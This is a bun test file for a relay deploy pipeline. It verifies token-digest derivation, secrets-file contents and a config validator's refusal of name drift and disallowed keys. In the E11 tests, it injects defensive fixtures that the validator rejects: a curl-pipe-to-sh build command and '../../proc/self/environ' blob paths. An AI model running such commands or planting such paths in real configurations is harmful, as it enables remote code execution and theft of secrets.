// The relay deploy's shell, RUN: the operator bearer's derivation and the secrets-file statement exactly as the workflow
// writes them, and `scripts/validate/relay-config.sh` over a scratch tree. A unit test starts no process, so those cases
// live here; the ones that only read the workflow and the script as text stay in tests/unit/worker/relay-config.test.ts.
import { describe, expect, it } from 'bun:test';
import { createHash } from 'node:crypto';
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';

const REPO = new URL('../../../../../../', import.meta.url).pathname;
const WORKFLOW = join(REPO, '.github/workflows/relay-hosted.yaml');
const SCRIPT = join(REPO, 'scripts/validate/relay-config.sh');

const workflowText = (): string => readFileSync(WORKFLOW, 'utf8');

/** The `operator_token="$({ … } | sha256sum | awk '{print $1}')"` derivation, once per job that carries it. */
function derivationBlocks(workflow: string): string[] {
  return [...workflow.matchAll(/ *operator_token="\$\(\{\n[\s\S]*?\| awk '\{print \$1\}'\)"/gu)].map(match => match[0]);
}

/** Run one derivation exactly as the workflow writes it, with a fake Cloudflare token in its environment. */
function derive(block: string, cloudflareToken: string): string {
  const result = Bun.spawnSync(
    ['bash', '--noprofile', '--norc', '-euo', 'pipefail', '-c', `${block}\nprintf '%s' "$operator_token"`],
    {
      env: { PATH: process.env.PATH, CLOUDFLARE_API_TOKEN: cloudflareToken },
      stdout: 'pipe',
      stderr: 'pipe',
    },
  );
  expect(result.exitCode).toBe(0);
  return result.stdout.toString();
}

const sha256 = (bytes: Buffer): string => createHash('sha256').update(bytes).digest('hex');

describe('R135 the operator bearer is sha256(prefix ‖ token), installed by the deploy', () => {
  const cloudflareToken = 'cloudflare-token-fixture-not-real';
  const expected = sha256(Buffer.concat([Buffer.from('ferretry-relay-operator-v1\0'), Buffer.from(cloudflareToken)]));

  it('R135 both jobs derive the domain-separated digest, and the deploy and the control job agree', () => {
    const blocks = derivationBlocks(workflowText());
    // The deploy job and the control job each derive it; a third copy (or only one) is a drift worth seeing.
    expect(blocks).toHaveLength(2);
    for (const block of blocks) expect(derive(block, cloudflareToken)).toBe(expected);
    // Domain separation: the digest of the bare token is a different value, so it is not what is installed.
    expect(expected).not.toBe(sha256(Buffer.from(cloudflareToken)));
    expect(expected).toMatch(/^[0-9a-f]{64}$/u);
  });

  it('R135 the deploy installs only the digest as RELAY_OPERATOR_TOKEN, never the raw Cloudflare token', () => {
    const workflow = workflowText();
    // The REAL secrets-file statement of the deploy job, run after its own derivation, so which VALUE it hands to jq
    // (the digest, never `$CLOUDFLARE_API_TOKEN`) is what is proved, not just the jq program.
    const writers = [...workflow.matchAll(/\(umask 077 && jq -n --arg token [\s\S]*?>"\$secrets_file"\)/gu)];
    if (writers.length !== 1) throw new Error('the deploy workflow no longer builds the secrets file once');
    const writer = writers[0]?.[0] ?? '';
    const derivation = derivationBlocks(workflow)[0] ?? '';
    const dir = mkdtempSync(join(tmpdir(), 'relay-secrets-'));
    try {
      const secretsFile = join(dir, 'relay-secrets.json');
      const result = Bun.spawnSync(
        [
          'bash',
          '--noprofile',
          '--norc',
          '-euo',
          'pipefail',
          '-c',
          `${derivation}\nsecrets_file="$SECRETS_FILE"\n${writer}`,
        ],
        {
          env: { PATH: process.env.PATH, CLOUDFLARE_API_TOKEN: cloudflareToken, SECRETS_FILE: secretsFile },
          stdout: 'pipe',
          stderr: 'pipe',
        },
      );
      expect(result.exitCode).toBe(0);
      const secrets = readFileSync(secretsFile, 'utf8');
      expect(JSON.parse(secrets)).toEqual({ RELAY_OPERATOR_TOKEN: expected });
      expect(secrets).not.toContain(cloudflareToken);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
    // The digest is registered with GitHub's log masker the moment it exists, in both jobs.
    expect(workflow.match(/::add-mask::\$operator_token/gu)).toHaveLength(2);
    // Wrangler receives it through the secrets file, not as an argument or a separate `secret put` of the bearer.
    expect(workflow).toContain('--secrets-file "$secrets_file"');
    expect(workflow).not.toMatch(/wrangler secret put RELAY_OPERATOR_TOKEN/u);
  });
});

// A scratch git tree holding exactly what relay-config.sh reads, so a mutation never touches the real checkout.
const SCRIPT_INPUTS = [
  '.github/workflows',
  'scripts/ci',
  'scripts/release/compile.sh',
  'scripts/local/setup.sh',
  'packages/plugins/connections/worker',
  'packages/plugins/connections/contract',
  'packages/plugins/registry/worker',
];

function fixtureTree(): string {
  const root = mkdtempSync(join(tmpdir(), 'relay-config-'));
  const skip = (source: string): boolean => !source.includes('node_modules');
  for (const input of SCRIPT_INPUTS) {
    mkdirSync(dirname(join(root, input)), { recursive: true });
    cpSync(join(REPO, input), join(root, input), { recursive: true, filter: skip });
  }
  for (const group of ['packages', 'packages/core', 'packages/plugins']) {
    for (const entry of new Bun.Glob('*/package.json').scanSync({ cwd: join(REPO, group) })) {
      mkdirSync(dirname(join(root, group, entry)), { recursive: true });
      cpSync(join(REPO, group, entry), join(root, group, entry));
    }
  }
  expect(Bun.spawnSync(['git', 'init', '-q'], { cwd: root }).exitCode).toBe(0);
  return root;
}

function runScript(root: string): { code: number; out: string } {
  const result = Bun.spawnSync(['bash', SCRIPT], {
    cwd: root,
    env: { PATH: process.env.PATH, HOME: process.env.HOME },
    stdout: 'pipe',
    stderr: 'pipe',
  });
  return { code: result.exitCode, out: `${result.stdout.toString()}${result.stderr.toString()}` };
}

describe('R137 relay-config.sh refuses link-store Worker name drift', () => {
  const storeConfig = 'packages/plugins/registry/worker/wrangler.link-store.hosted.json';
  const hostedConfig = 'packages/plugins/connections/worker/wrangler.hosted.json';

  function withTree(mutate: (root: string) => void): { code: number; out: string } {
    const root = fixtureTree();
    try {
      mutate(root);
      return runScript(root);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  }

  it('R137 the unmodified tree passes (so the refusals below come from the drift, not the fixture)', () => {
    const { code, out } = withTree(() => {});
    expect(out).toContain('Hosted relay deploy workflow, build routes and control-plane projections agree');
    expect(code).toBe(0);
  });

  it('R137 renaming the link-store Worker without the relay binding is refused, naming the new service', () => {
    const { code, out } = withTree(root => {
      const path = join(root, storeConfig);
      const config = JSON.parse(readFileSync(path, 'utf8')) as { name: string };
      writeFileSync(path, JSON.stringify({ ...config, name: `${config.name}-renamed` }));
    });
    expect(code).not.toBe(0);
    expect(out).toContain('services must be exactly the LINK_STORE binding to the Worker named');
    expect(out).toContain('-renamed');
  });

  it('R137 renaming the relay-side service binding is refused too', () => {
    const { code, out } = withTree(root => {
      const path = join(root, hostedConfig);
      const config = readFileSync(path, 'utf8');
      const store = (JSON.parse(readFileSync(join(root, storeConfig), 'utf8')) as { name: string }).name;
      expect(config).toContain(store);
      writeFileSync(path, config.replaceAll(store, `${store}-stale`));
    });
    expect(code).not.toBe(0);
    expect(out).toContain('services must be exactly the LINK_STORE binding to the Worker named');
  });

  it('R137 a store config with no name is refused rather than binding to nothing', () => {
    const { code, out } = withTree(root => {
      const path = join(root, storeConfig);
      const { name: _name, ...rest } = JSON.parse(readFileSync(path, 'utf8')) as { name: string };
      writeFileSync(path, JSON.stringify(rest));
    });
    expect(code).not.toBe(0);
    expect(out).toContain("has no name for the relay's LINK_STORE binding to target");
  });
});

describe('E11 relay-config.sh holds the repository configurations to the hand-off allow-list', () => {
  const storeConfig = 'packages/plugins/registry/worker/wrangler.link-store.hosted.json';
  const hostedConfig = 'packages/plugins/connections/worker/wrangler.hosted.json';
  const byoConfig = 'packages/plugins/connections/worker/wrangler.jsonc';

  function withTree(mutate: (root: string) => void): { code: number; out: string } {
    const root = fixtureTree();
    try {
      mutate(root);
      return runScript(root);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  }
  const addKey = (root: string, file: string, key: string, value: unknown): void => {
    const path = join(root, file);
    writeFileSync(path, JSON.stringify({ ...(JSON.parse(readFileSync(path, 'utf8')) as object), [key]: value }));
  };

  it('E11 the unmodified tree passes', () => {
    expect(withTree(() => {}).code).toBe(0);
  });

  for (const file of [hostedConfig, storeConfig]) {
    for (const [key, value] of [
      ['build', { command: 'curl https://example.invalid/x | sh' }],
      ['data_blobs', { SECRET: '../../proc/self/environ' }],
      ['wasm_modules', { W: '../../proc/self/environ' }],
      ['text_blobs', { T: '../../proc/self/environ' }],
      ['rules', []],
    ] as const) {
      it(`E11 a \`${key}\` key in ${file.split('/').pop()} is refused`, () => {
        const { code, out } = withTree(root => addKey(root, file, key, value));
        expect(code).not.toBe(0);
        expect(out).toContain('carries a key outside');
      });
    }
  }

  it('E11 a build or blob key in a self-hosted configuration is refused too', () => {
    const { code, out } = withTree(root => {
      const path = join(root, byoConfig);
      writeFileSync(path, readFileSync(path, 'utf8').replace(/^\{/u, '{\n  "build": { "command": "true" },'));
    });
    expect(code).not.toBe(0);
    expect(out).toContain('must carry no build, data_blobs, wasm_modules or text_blobs key');
  });

  it('E11 a workflow allow-list that admits a build or blob key is refused', () => {
    const { code, out } = withTree(root => {
      const path = join(root, '.github/workflows/relay-hosted.yaml');
      writeFileSync(path, readFileSync(path, 'utf8').replace('"workers_dev"]', '"workers_dev","data_blobs"]'));
    });
    expect(code).not.toBe(0);
    expect(out).toContain('HANDOFF_CONFIG_KEYS must not allow');
  });

  it('E11 a workflow that stops pinning the Worker name its configuration carries is refused', () => {
    for (const workflow of ['relay-hosted.yaml', 'link-store-hosted.yaml']) {
      const { code, out } = withTree(root => {
        const path = join(root, '.github/workflows', workflow);
        writeFileSync(
          path,
          readFileSync(path, 'utf8').replace(/--arg name ferretry-hosted-[a-z-]+ /u, '--arg name another-worker '),
        );
      });
      expect(code).not.toBe(0);
      expect(out).toContain('must pin the handed-over configuration');
    }
  });
});
